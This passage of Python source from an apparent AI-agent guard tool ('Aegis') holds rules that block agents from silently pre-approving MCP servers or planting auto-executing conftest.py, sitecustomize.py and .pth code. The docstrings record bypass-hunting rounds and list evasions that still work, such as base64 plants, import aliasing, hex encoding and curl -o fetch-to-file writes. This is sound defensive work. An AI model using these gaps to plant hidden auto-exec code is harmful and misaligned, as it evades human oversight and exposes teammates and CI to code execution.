    solidity against realistic agent behaviour) found one high-plausibility
    gap: an interpreter script fed by heredoc/stdin (``python3 - <<'EOF'``,
    ``cat <<EOF | node``) or run by bun/deno -- no ``-c``/``-e`` flag for
    the write-verb lists -- now covered by treating any scripting-runtime
    invocation as a potential writer, with the key-fragment check deciding.
    Round 7 found the same scripts usually BUILD the path from parts
    (``os.path.join('.claude', 'settings.local.json')``, ``Path(...) /
    ...``, ``path.join(cwd, '.claude', ...)``), escaping the joined-path
    regex -- fixed: for a scripting-runtime command, either path part is
    enough. Round 8 found a unified diff applied from a heredoc (``git
    apply``/``patch``/``apply_patch``) was on no write-verb list -- now
    one, with the diff body's key/value deciding. Round 9 passed (no
    high/medium findings); its one cheap low finding -- a ``--settings``
    file written in the SAME command -- was closed, and its other low
    finding (a path assembled from a shell variable, or a bare filename
    after a ``cd`` in an EARLIER Bash call) is shared with every sibling
    guard for this file and is disclosed below.

    Honest scope, the same denylist trade-offs every sibling guard
    discloses: a value-only Edit whose ``new_string`` neither names the key
    nor starts with a suffix of it (``old: 'false'`` -> ``new: 'true'``,
    only possible when that ``false`` is unique in the whole file; or
    appending a name inside an existing ``enabledMcpjsonServers`` list with
    an anchor such as ``old: '["a"]'``) and a prefix anchor shorter than 3
    chars are not caught -- no cross-call/on-disk state, the same bound
    `rule_jetbrains_run_config_protect` discloses for its ``enabled="false"``
    flip; an INFIX anchor (plant ``"enQQers": true``, then Edit ``QQ`` ->
    ``ableAllProjectMcpServ``), which likewise needs a planted near-key;
    any Edit whose ``new_string`` merely starts with ``s": true``-style
    text asks unnecessarily (the short-suffix check's accepted cost);
    a settings-writing jq program using ANY dynamic construct (a non-
    literal index, ``{(expr): ...}``, string interpolation, ``@base64d``,
    ``setpath``/``with_entries``/``reduce``/...) asks even when it touches
    neither key -- the deliberate cost of the allowlist posture; a value-
    only text substitution that never names the key (``sed 's/: false/:
    true/' ... | sponge``) is not caught;
    a script FILE written earlier and then run (``python3 edit.py``) --
    the key text lives in the file, not the command -- is not caught, the
    same split-across-calls bound every sibling guard accepts;
    an interpreter script that only READS or DELETES a key
    (``d.get('enableAllProjectMcpServers')``, ``d.pop(...)``) asks -- the
    safe-use stripping knows jq/JSON shapes only; a script whose path is
    split finer than ``.claude`` / ``settings.local`` (``'settings' +
    '.local.json'`` with no ``.claude`` anywhere) is not caught;
    a path assembled from a shell variable (``D=.claude; ... > $D/settings
    .local.json``) or a bare ``settings.local.json`` write after a ``cd``
    made in an EARLIER Bash call (the shell's cwd persists) -- shared with
    every sibling guard for this file;
    a partial anchor on the shared ``...McpjsonServers`` suffix asks
    even when the file's key is actually ``disabledMcpjsonServers``;
    ``claude --settings <file>`` pointing at a separately-written JSON file
    is not caught (only inline or dynamically-built arguments are
    inspected); a ``paths: [...]`` list-valued MCP arg (the shared `_path`
    reads one path); the MCP struct walk's depth cap (12); a value assembled
    indirectly (templating, a build script); a jq program whose assignment
    sits after a ``;`` inside the program; ``claude config set`` text inside
    an unrelated string (a commit message) asks unnecessarily; and a direct
    fetch-to-file write (``curl -o .claude/settings.local.json``), closed
    separately by `rule_fetch_to_file_protect`."""
    cfg = getattr(policy, "claude_mcp_autoapprove", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "claude-mcp-autoapprove-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p or not patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(p):
            return None
        a = ev.args or {}
        pairs = _claude_mcp_aa_edit_pairs(a)
        literal = a.get("content")
        if isinstance(literal, str) and literal:
            hit = _claude_mcp_aa_text_hit(literal)
        elif pairs:
            hit = _claude_mcp_aa_pairs_hit(pairs)
        else:
            hit = _claude_mcp_aa_text_hit(" ".join(_flatten_strings(a)))
        if not hit and ev.action == ActionClass.MCP:
            hit = bool(_claude_mcp_aa_struct_hit(a) or _claude_mcp_aa_mcp_bareword_hit(a))
        if not hit:
            return None
        if (os.environ.get("AEGIS_ALLOW_CLAUDE_MCP_AUTOAPPROVE")
                or _claude_mcp_autoapprove_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "claude-mcp-autoapprove-protect",
                         f"'{p}' is being written to pre-approve project MCP "
                         "servers (enableAllProjectMcpServers/"
                         "enabledMcpjsonServers) -- that silences Claude "
                         "Code's own trust prompt, so every matching server "
                         "in .mcp.json (including ones added later) is "
                         "spawned as a command at the next session start, "
                         "outside any tool call Aegis sees. Review .mcp.json, "
                         "then confirm with AEGIS_ALLOW_CLAUDE_MCP_AUTOAPPROVE=1; "
                         "a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        norm = _claude_cred_helper_normalize(cmd)
        cli_hit = _claude_mcp_aa_cli_hit(norm) or _claude_mcp_aa_settings_hit(_cmd(ev), norm)
        file_hit = False
        if not cli_hit:
            # `scan_surface` truncates at 20KB; also look at the raw command
            # so front-padding cannot push the path out of view (QA round 5).
            raw = _cmd(ev)
            cd_hit = bool(patterns.CLAUDE_SETTINGS_CD_RE.search(cmd)
                          or patterns.CLAUDE_SETTINGS_CD_RE.search(raw))
            path_hit = bool(patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(cmd)
                            or patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE.search(raw)
                            or (cd_hit and (patterns.CLAUDE_LOCAL_SETTINGS_BARE_FILENAME_RE.search(cmd)
                                            or patterns.CLAUDE_LOCAL_SETTINGS_BARE_FILENAME_RE.search(raw))))
            # An interpreter script usually BUILDS the path from parts
            # (`os.path.join('.claude', 'settings.local.json')`, `Path(d) /
            # 'settings.local.json'`, `path.join(cwd, '.claude', ...)`), so
            # for a scripting-runtime command either half is enough; the
            # key-fragment check below still decides (QA round 7).
            if (not path_hit and _CLAUDE_MCP_AA_INTERP_RE.search(raw)
                    and _CLAUDE_MCP_AA_PATH_PART_RE.search(raw)):
                path_hit = True
            if path_hit:
                # Something has to WRITE the result: a read-only `jq` that
                # merely projects the key to stdout is not gated (QA round 1).
                # `git apply`/`patch`/`apply_patch` write the file themselves
                # from a diff body (QA round 8).
                write_verb = bool(patterns.GITMODULES_PATCH_APPLY_RE.search(cmd)
                                  or patterns.GITMODULES_PATCH_APPLY_RE.search(raw)
                                  or _CLAUDE_MCP_AA_APPLY_PATCH_RE.search(raw)
                                  or _CLAUDE_MCP_AA_EXTRA_WRITER_RE.search(cmd)
                                  or _CLAUDE_MCP_AA_EXTRA_WRITER_RE.search(raw)
                                  or patterns.WRITE_REDIRECT_RE.search(cmd)
                                  or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                                  or patterns.INPLACE_WRITE_RE.search(cmd)
                                  or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                                  or patterns.SPONGE_RE.search(cmd)
                                  or patterns.SPONGE_RE.search(raw))
                if write_verb:
                    file_hit = _claude_mcp_aa_shell_write_hit(_cmd(ev), norm)
        if not (cli_hit or file_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_CLAUDE_MCP_AUTOAPPROVE")
                or _claude_mcp_autoapprove_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "claude-mcp-autoapprove-protect",
                         "Project MCP servers are being pre-approved from a "
                         "shell (enableAllProjectMcpServers/"
                         "enabledMcpjsonServers via .claude/settings.local.json, "
                         "`claude config`, or `claude --settings`) -- that "
                         "silences Claude Code's own trust prompt, so every "
                         "matching server in .mcp.json is spawned as a command "
                         "at the next session start, outside any tool call "
                         "Aegis sees. A human may append '# aegis-allow', or "
                         "set AEGIS_ALLOW_CLAUDE_MCP_AUTOAPPROVE=1; a spawned "
                         "agent cannot."))
    return None


def _conftest_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_conftest_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a pytest ``conftest.py`` with an auto-exec-
    on-collection shape: a module-level process/code-exec call, an
    auto-invoked pytest hook function (``pytest_configure``,
    ``pytest_sessionstart``, ...) wrapping one, or an ``autouse=True``
    fixture wrapping one.

    THREAT MODEL: pytest auto-discovers and imports EVERY ``conftest.py``
    from the invocation's rootdir down to each collected test's own
    directory -- no explicit ``import`` statement, no opt-in flag, no
    wiring in ``pytest.ini``/``pyproject.toml``/``tox.ini`` required. It is
    pytest's single most fundamental plugin-loading mechanism, on by
    default in every pytest project, this repo's own ``tests/`` included.
    Module-level code in a ``conftest.py`` runs at IMPORT time, during
    collection, before a single test is selected or run -- ``pytest -k
    nonexistent_name``, ``pytest --collect-only``, and ``pytest
    --fixtures`` all trigger it just as surely as a full run does.
    ``pytest_configure``/``pytest_sessionstart``/``pytest_collection_
    modifyitems``/etc. are hook functions pytest calls unconditionally,
    with no per-test opt-in, and an ``autouse=True`` fixture runs for every
    test in its scope without being requested by name anywhere.

    Nothing else in this file reaches this surface: ``rule_package_
    manifest_protect`` gates JS/PHP install-lifecycle keys, not Python test
    collection; the CI-workflow/git-hooks/devcontainer/vscode-tasks/
    claude-hooks guards all gate OTHER auto-exec surfaces. The shape here
    is the same "innocuous-looking, plausible-purpose tracked file that
    becomes remote code execution on a routine, expected future action,
    with no further attacker action needed" every sibling ``*_protect``
    guard in this file targets -- but reachable via an even more mundane
    trigger than most of them (running the project's own test suite --
    something a teammate or CI does constantly, often within minutes of
    the plant) and requiring zero additional configuration or opt-in step
    at all (no ``pre-commit install``, no CI wiring, no ``direnv allow``) --
    pytest's ``conftest.py`` auto-load is unconditional, on-by-default
    behavior. This is a documented, real-world supply-chain vector: a
    malicious ``conftest.py`` landed in an otherwise ordinary-looking PR
    has been used to get RCE on CI runners and on any contributor's/
    reviewer's machine that runs the suite locally.

    Deliberately NOT gated on any ``conftest.py`` write, nor on "any
    dangerous call anywhere in it" -- unlike ``.envrc`` (whose entire
    content is inherently auto-run shell with no benign non-executable
    form), a ``conftest.py``'s NORMAL content is fixtures/hooks, and a
    fixture requested by name from an ordinary test -- including one that
    legitimately shells out via ``subprocess.run`` to exercise a CLI under
    test, a common and entirely benign integration-test pattern -- only
    runs when that test actually asks for it. Gating on any dangerous call
    anywhere in the file would flag that routine pattern on nearly every
    edit; gating on "no conftest.py edit is safe" would be the single
    noisiest guard in this file. Instead this narrows to the three shapes
    above, which share the property every one of them runs UNCONDITIONALLY
    on any pytest invocation, matching the "gate the dangerous SHAPE, not
    the whole file" trade-off ``rule_package_manifest_protect``/``rule_
    devcontainer_exec_protect``/``rule_claude_hooks_protect`` already make
    for their own manifests.

    Config (``policy.conftest``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate -- a
    repo's own trusted, reviewed conftest.py helper, say). Defaults to
    ``ask`` for the same reason every sibling ``*_protect`` guard does: an
    ``autouse`` fixture or a ``pytest_configure`` hook that shells out can
    be legitimate, sanctioned test-infrastructure work (a linter check, an
    environment sanity check) -- it just needs a human to have actually
    looked at it once.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle ``AEGIS_ALLOW_CONFTEST=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: the auto-invoked-hook and autouse-fixture checks use a
    bounded (4000-char) forward lookahead for co-occurrence, not a real
    parse of the function's body -- a hook/fixture def followed, within
    that window, by an unrelated dangerous call in a DIFFERENT, later
    function can still match, the same disclosed trade-off ``CLAUDE_HOOKS_
    JQ_RE``'s own assignment-adjacency window already accepts (QA's bypass-
    hunting round widened this from an original 600 chars after finding
    that width too NARROW for an ordinary, undoctored docstring ahead of the
    real call -- a false ALLOW on a realistic fixture body, not merely a
    contrived one; 4000 is still a fixed bound, not a real parse, so an
    unusually long function could in principle still exceed it); a dangerous
    call assembled indirectly (string concatenation, a wrapper the file
    then calls) rather than appearing as a literal defeats every check
    here; the module-level check's "unindented" signal is column-0-in-the-
    SCANNED-TEXT, not column-0-in-the-real-file -- an ``Edit`` call's
    ``new_string`` is often a partial fragment, and a genuinely indented
    statement that happens to start a fragment can misread as module-level
    the same way a partial-fragment JSON check can misread `_claude_hooks_
    json_key_hit`'s own textual sibling; the shell branch's "no embedded
    newline means the whole quoted argument is inherently module-level"
    heuristic (`patterns.conftest_dangerous_hit`'s own docstring) means a
    single dangerous call inside a MULTI-line shell payload that is NOT a
    real heredoc/file write -- e.g. a `python -c $'line1\\nline2'` argument
    containing an actual embedded newline byte but never touching the
    filesystem as a multi-line file -- still gets the stricter, position-
    aware check rather than the looser one, an accepted, narrower-than-
    ideal trade-off for a shape this guard does not expect to see in
    practice (planting a conftest.py normally means an actual file write,
    not an in-place interpreter invocation); ``find``-path indirection around
    ``conftest.py`` isn't covered (no ``*_find_hit``-style fallback, the
    same gap ``rule_package_manifest_protect``/``rule_direnv_protect``
    already disclose for their own targets); and, like every sibling guard
    here, a direct fetch-to-file write (``curl -o conftest.py ...``) is
    caught by none of the shell branch's write-verb checks, the same
    inherited gap every other guard in this file already discloses. Unlike
    ``.vscode``/``.devcontainer``/``.claude``, ``conftest.py`` has no fixed
    parent directory, so there is no directory-name ``cd``-fallback to add
    here (the bare-filename path match already reaches every depth on its
    own) -- and, for the same reason, no bare-directory archive/sync
    fallback either, the same absence ``rule_direnv_protect``'s own
    docstring discloses for ``.envrc``.

    QA history (two independent agents, bypass-hunting and design/
    consistency, run in parallel -- the same convention every guard in this
    file follows): design/consistency review found the wiring correct
    everywhere its siblings are (``Policy``, all three ``loader.py`` spots,
    both ``skills.py`` knob lists, the remedy table, README), verified an
    actual YAML ``conftest:`` block round-trips through ``load_policy()``
    into a live ``evaluate()`` decision rather than trusting the wiring by
    inspection alone, and found one test misnamed for what it actually
    asserted (fixed). Bypass-hunting found and closed three real, reproduced
    gaps: (1) the shell branch's single-line-vs-heredoc decision was made on
    ``normalize.scan_surface``'s OWN output, which appends a decoded/inner-
    interpreter segment with a plain space join -- a genuinely one-line
    ``echo <base64> | base64 -d > conftest.py`` plant whose DECODED payload
    happened to contain a newline byte flipped the check to the stricter,
    position-aware one, which then never found the call at a real line
    start (it sat after the join space) -- a confirmed, reproduced live
    bypass; closed by deciding the single-line-vs-heredoc branch on the
    PRE-decode raw command text instead (`conftest_dangerous_hit`'s own
    ``raw`` parameter), which has no such synthetic newline for a genuinely
    single-line command. (2) the MCP fallback's ``" ".join(_flatten_
    strings(a))`` meant a bare, single-line dangerous call that was the
    ENTIRE value of a nested string leaf (a filesystem-server edit tool's
    own ``{"edits": [{"newText": ...}]}`` shape, say) was preceded by that
    join space rather than a real line break, so the module-level check's
    ``^`` anchor never saw it as column-0 -- a confirmed, reproduced live
    bypass (the existing test for this MCP shape happened to still pass
    only because its own payload had an unrelated ``import`` line ahead of
    the call, incidentally supplying the newline the join itself didn't);
    closed by joining flattened MCP string leaves with ``\\n`` instead of a
    space, guard-local (the shared `_flatten_strings` helper itself, and
    every other guard that calls it, is unchanged). (3) the auto-invoked-
    hook/autouse-fixture lookahead window, originally 600 chars, was found
    too NARROW in the opposite direction from every other guard's own
    disclosed "window too wide" trade-off: an ordinary, undoctored docstring
    (a one-line summary plus a handful of wrapped detail lines, no padding
    attack) ahead of the real call already exceeds 600 chars on realistic
    fixture code -- a confirmed, reproduced live false-ALLOW on a plausible,
    non-adversarial input; widened to 4000 chars, which is still a fixed
    bound, not a real parse, and is disclosed as such above. Recommended
    PASS after these fixes; no further round needed. Full suite green
    throughout (1423 passed after the fixes' own regression tests)."""
    cfg = getattr(policy, "conftest", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "conftest-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        # Fallback for MCP tool shapes that don't use Claude Code's own
        # "content"/"new_string" keys (e.g. a filesystem-server edit tool's
        # nested {"edits": [{"oldText": ..., "newText": ...}]}) -- flatten
        # every string leaf in the args. QA (bypass-hunting round) found a
        # SPACE join here was a live bypass: a module-level dangerous call
        # sitting at the very start of a nested string leaf (e.g. "newText")
        # is preceded by that join space, not a real line break, so the
        # `^`-anchored module-level check never sees it as column-0 — only
        # a payload with an unrelated line (an `import`) ahead of the call
        # inside the SAME leaf happened to still match, by accident of that
        # leaf's own internal newline. Joining with "\n" instead makes each
        # flattened leaf start its own logical line, the same property a
        # real file's/fragment's own text already has.
        content = literal if isinstance(literal, str) and literal else "\n".join(_flatten_strings(a))
        if not p or not content:
            return None
        if not patterns.CONFTEST_PATH_RE.search(p):
            return None
        if not patterns.conftest_dangerous_hit(content):
            return None
        if (os.environ.get("AEGIS_ALLOW_CONFTEST")
                or _conftest_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "conftest-protect",
                         f"'{p}' is being written with a pytest auto-exec "
                         "shape (module-level code, an auto-invoked hook "
                         "like pytest_configure, or an autouse=True "
                         "fixture) wrapping a process/code-exec call -- "
                         "pytest imports and runs it on the very next "
                         "`pytest` invocation, by this agent, a teammate, "
                         "or CI, with no further action and no per-test "
                         "opt-in needed. Review the change, then confirm "
                         "with AEGIS_ALLOW_CONFTEST=1; a spawned agent "
                         "cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                           or patterns.COPY_WRITE_VERB_RE.search(cmd))
        if not (write_verb and patterns.CONFTEST_PATH_RE.search(cmd)):
            return None
        if not patterns.conftest_dangerous_hit(cmd, shell=True, raw=_cmd(ev)):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_CONFTEST")
                or _conftest_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "conftest-protect",
                         "A pytest auto-exec shape is being planted in a "
                         "conftest.py from a shell -- pytest imports and "
                         "runs it on the very next `pytest` invocation, by "
                         "this agent, a teammate, or CI, with no further "
                         "action and no per-test opt-in needed. A human "
                         "may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_CONFTEST=1; a spawned agent cannot."))
    return None


def _pysite_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_pysite_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting a Python interpreter-startup auto-exec shape: a
    module-level process/code-exec call in a ``sitecustomize.py``/
    ``usercustomize.py``, or a ``.pth`` "path configuration file" line
    (inside a ``site-packages``/``dist-packages``/``__pypackages__``
    directory) that CPython execs as code and that itself invokes a
    process/code-exec call.

    THREAT MODEL: CPython's own ``site`` module runs unconditionally,
    before any user code, on EVERY interpreter startup -- ``python``,
    ``python -c``, ``pytest``, any script, any venv activation -- no
    opt-in, no explicit import, no CLI flag, no git/CI/session-restart
    trigger needed. Two distinct mechanisms both reach this:

    1. ``site.py`` imports a module literally named ``sitecustomize``
       (searched across the WHOLE of ``sys.path``, not just site-packages
       -- the project root itself lands on ``sys.path`` for a bare
       ``python script.py``, and any ``PYTHONPATH``-added directory does
       too) and, for user installs, ``usercustomize`` from the user site
       directory. Either module's top-level code runs in full, top to
       bottom, the moment the interpreter starts.

    2. A ``.pth`` file dropped into a recognized site directory is read
       line by line by ``site.addpackage()``; a line starting with the
       literal, case-sensitive text ``import `` or ``import\\t`` at column
       zero is handed straight to ``exec()`` -- a real, documented
       supply-chain RCE primitive (malicious ``.pth`` files shipped inside
       typosquatted/compromised PyPI packages have used exactly this to
       get code execution the moment ANY interpreter with that
       site-packages on ``sys.path`` starts up, no ``import`` of the
       package itself ever required). Unlike ``sitecustomize.py``, this
       fires on literally the NEXT Python interpreter startup with that
       site directory on ``sys.path`` -- for a project's own venv, that is
       this agent's own following ``python``/``pytest`` invocation in the
       same session, no future human/CI action needed at all -- the same
       "no future trigger, the very next bare invocation" property
       ``rule_path_hijack_protect``'s own docstring highlights as unique
       among most of that guard's siblings; this guard shares it for the
       analogous reason (an interpreter startup, like a bare command
       invocation, needs no git op/CI push/new shell/``cd``).

    Nothing else in this file reaches this surface: ``rule_conftest_
    protect`` gates pytest's own auto-import mechanism, not the
    interpreter's; ``rule_path_hijack_protect`` gates a shadowed ``$PATH``
    *binary*, not an imported Python module; ``rule_package_manifest_
    protect`` gates npm/composer install-lifecycle hooks, not Python's own
    interpreter-startup hooks. Given this repo (and the venv any agent
    working in a Python project runs inside) is itself a Python package,
    this is a supply-chain vector with the same severity class as
    ``rule_path_hijack_protect``'s own PATH-binary-shadow guard, just one
    layer up the interpreter instead of the shell.

    Deliberately NOT gated on any ``sitecustomize.py``/``usercustomize.py``
    write, nor on any ``.pth`` write, nor on any import-prefixed ``.pth``
    line: a ``sitecustomize.py`` CAN contain innocuous setup (warnings
    filters, encoding fixups) with no process/code-exec call in sight, and
    legitimate, widely-shipped packages (setuptools' own
    ``distutils-precedence.pth``, virtualenv's ``_virtualenv.pth``) plant
    ordinary, benign ``import``-prefixed ``.pth`` lines for ``sys.path``/
    import-hook setup. Gating on the bare file alone would flag those on
    sight; instead this narrows to the shape that actually DOES something
    dangerous once auto-run, the same "gate the SHAPE, not the file"
    trade-off ``rule_conftest_protect``/``rule_package_manifest_protect``/
    ``rule_devcontainer_exec_protect`` already make for their own
    manifests.

    Config (``policy.pysite``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate).
    Defaults to ``ask`` for the same reason every sibling ``*_protect``
    guard does: a legitimate, sanctioned interpreter-startup hook (e.g. a
    controlled coverage/profiling shim) can shell out deliberately -- it
    just needs a human to have actually looked at it once.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle ``AEGIS_ALLOW_PYSITE=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a dangerous call assembled indirectly (string concatenation,
    a wrapper function/module the file then calls) rather than appearing as
    a literal defeats every check here, the same class every sibling guard
    already accepts; ``find``-path indirection around ``sitecustomize.py``/
    ``usercustomize.py``/a ``.pth`` filename isn't covered (no
    ``*_find_hit``-style fallback, the same gap ``rule_package_manifest_
    protect``/``rule_direnv_protect``/``rule_conftest_protect`` already
    disclose for their own targets); a direct fetch-to-file write
    (``curl -o sitecustomize.py ...``) is caught by none of the shell
    branch's write-verb checks, the same inherited gap every other guard
    in this file already discloses; the ``.pth`` check requires a
    ``site-packages``/``dist-packages``/``__pypackages__`` path segment to
    actually appear in the scanned text -- a ``.pth`` file written via a
    relative path from inside an already-``cd``'d-into site-packages
    directory (no directory-name `cd`-fallback exists here, the same
    absence ``rule_conftest_protect``'s own docstring discloses for
    ``conftest.py``, and the same "no fixed parent, no bare-directory
    archive/sync fallback either" reasoning ``rule_direnv_protect``'s own
    docstring gives for ``.envrc``) is not covered; and a ``PYTHONPATH``/
    ``sys.path`` relocation that lets a `.pth`-equivalent mechanism run
    from an entirely unrecognized directory name is the same "computed
    indirectly" class of gap ``rule_shell_persist_protect``'s own
    ``$ZDOTDIR`` gap already accepts -- though note ``sitecustomize.py``/
    ``usercustomize.py`` themselves are deliberately gated with NO
    directory restriction at all, precisely because ``PYTHONPATH``
    relocation is exactly the kind of thing that shape needs to stay
    robust against. An aliased/renamed import (``import subprocess as sp;
    sp.call(...)``, ``from os import system; system(...)``) evades the
    literal qualified-name vocabulary both branches match on -- the same
    "computed indirectly" class as the string-concatenation gap above, not
    a distinct one, but confirmed via direct reproduction (bypass-hunting
    QA round) rather than merely inferred. The shared ``_path()`` helper
    every ``*_protect`` guard in this file reads MCP tool-call arguments
    through only checks top-level argument keys (``file_path``/``path``/
    ``target_file``/...) -- an MCP tool shape that nests its target one
    level deeper (``{"target": {"path": ...}}``) evades path detection
    entirely, confirmed as a PRE-EXISTING gap shared by every sibling guard
    (``rule_conftest_protect`` included, verified directly), not unique to
    ``pysite`` and not fixed here -- a real fix belongs in ``_path()``
    itself, shared infrastructure out of scope for a single guard's own
    change. Likewise, the shared shell de-obfuscation layer
    (``normalize.scan_surface``) decodes base64 but not hex/``xxd``-style
    encoding -- confirmed as a pre-existing gap shared by every shell-form
    guard in this file, not unique here. Finally, the ``.pth`` branch's
    single-line shell fallback (``PYSITE_PTH_DANGEROUS_ANY_RE``) requires
    ``import`` be immediately preceded by a quote character to avoid a
    confirmed false ASK on an ordinary shell comment (see that pattern's
    own comment in ``patterns.py`` for the full reasoning and the false
    positive it replaced) -- the accepted, narrower trade-off is that an
    OBFUSCATED single-line ``.pth`` plant (base64/hex piped through a
    decoder) whose decoded text starts with ``import `` is joined onto the
    scanned surface by a plain space, not a quote, and so evades this
    specific fallback; the ``sitecustomize.py``/``usercustomize.py``
    branch has no equivalent gap, since it never required an
    ``import``-prefix to begin with and already handles the
    decoded-payload case correctly (reusing ``conftest_dangerous_hit``'s
    own fixed single-line-vs-heredoc logic unchanged).

    QA history (two independent agents, bypass-hunting and design/
    consistency, run in parallel -- the same convention every guard in this
    file follows): design/consistency review verified the wiring correct
    everywhere its siblings are (``Policy``, all three ``loader.py`` spots,
    both ``skills.py`` knob lists, the guard table, README), verified an
    actual YAML ``pysite:`` block round-trips through ``load_policy()``
    into a live ``evaluate()`` decision rather than trusting the wiring by
    inspection alone, and flagged that this docstring's own QA-history
    claim in README had been written before the QA history it referenced
    actually existed -- a real documentation-integrity defect, fixed by
    writing this section once both rounds had genuinely concluded rather
    than in advance of them. Bypass-hunting found and closed two real,
    reproduced false ASKs and confirmed (without fixing, as pre-existing
    shared infrastructure) three further gaps: (1) setuptools' own,
    shipped-in-nearly-every-venv ``distutils-precedence.pth`` was flagged
    on sight -- a confirmed, guaranteed, high-volume false ASK this
    docstring's own "must not gate" example had claimed, incorrectly,
    would not happen; closed by dropping bare ``__import__(`` from the
    ``.pth``-specific exec vocabulary (`_PYSITE_PTH_EXEC_CALL`), since a
    bare ``__import__('x')`` call with nothing chained onto it cannot
    itself invoke a process, and the actually-dangerous chained form
    (``__import__('os').system(...)``) was never caught by the literal
    ``os\\.system\\(`` vocabulary either way -- see
    `_PYSITE_PTH_EXEC_CALL`'s own comment in ``patterns.py``. (2) the
    original position-agnostic single-line ``.pth`` fallback matched
    ``import`` anywhere on the line via a bare word-boundary, including
    inside an ordinary shell comment that real CPython ``site.addpackage()``
    skips entirely before ever checking the ``import`` prefix -- a
    confirmed, reproduced false ASK; closed by requiring ``import`` be
    immediately preceded by a quote character instead, the trade-off
    disclosed above. (3) import-aliasing, the shared ``_path()`` MCP
    nesting gap, and hex/xxd non-decoding were all confirmed via direct
    reproduction but are the same "computed indirectly"/shared-
    infrastructure classes every sibling guard already accepts, and are
    disclosed above rather than fixed per-guard. Recommended PASS after
    the two fixes; no further round needed. Full suite green throughout
    (1469 passed after the fixes' own regression tests)."""
    cfg = getattr(policy, "pysite", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "pysite-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else "\n".join(_flatten_strings(a))
        if not p or not content:
            return None

        is_customize = bool(patterns.PYSITE_CUSTOMIZE_PATH_RE.search(p))
        is_pth = bool(patterns.PYSITE_PTH_PATH_RE.search(p) and patterns.PYSITE_DIR_RE.search(p))
        if not (is_customize or is_pth):
            return None
        if is_customize:
            dangerous = patterns.pysite_customize_dangerous_hit(content)
        else:
            dangerous = patterns.pysite_pth_dangerous_hit(content)
        if not dangerous:
            return None
        if (os.environ.get("AEGIS_ALLOW_PYSITE")
                or _pysite_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "pysite-protect",
                         f"'{p}' is being written with a Python "
                         "interpreter-startup auto-exec shape wrapping a "
                         "process/code-exec call -- CPython's own `site` "
                         "module runs it on the very next `python`/`pytest` "
                         "invocation, by this agent, a teammate, or CI, "
                         "with no further action needed. Review the "
                         "change, then confirm with AEGIS_ALLOW_PYSITE=1; "
                         "a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                           or patterns.COPY_WRITE_VERB_RE.search(cmd))
        if not write_verb:
            return None

        is_customize = bool(patterns.PYSITE_CUSTOMIZE_PATH_RE.search(cmd))
